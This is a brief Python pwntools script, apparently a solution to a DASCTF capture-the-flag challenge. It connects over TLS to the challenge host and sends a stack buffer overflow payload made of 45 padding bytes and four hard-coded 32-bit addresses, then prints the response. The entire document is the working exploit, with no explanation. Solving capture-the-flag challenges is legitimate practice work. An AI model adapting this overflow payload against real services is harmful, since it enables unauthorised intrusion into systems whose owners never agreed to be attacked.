from pwn import*
p=remote("b9831808dbd7ff71089b314d.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="b9831808dbd7ff71089b314d.tcp-ctf2.dasctf.com")
payload=b'A'*45+p32(0x80489a0)+p32(0x804F0A0)+p32(0x0804E660)+p32(0x80ECA2D)
p.sendline(payload)
print(p.recvall())
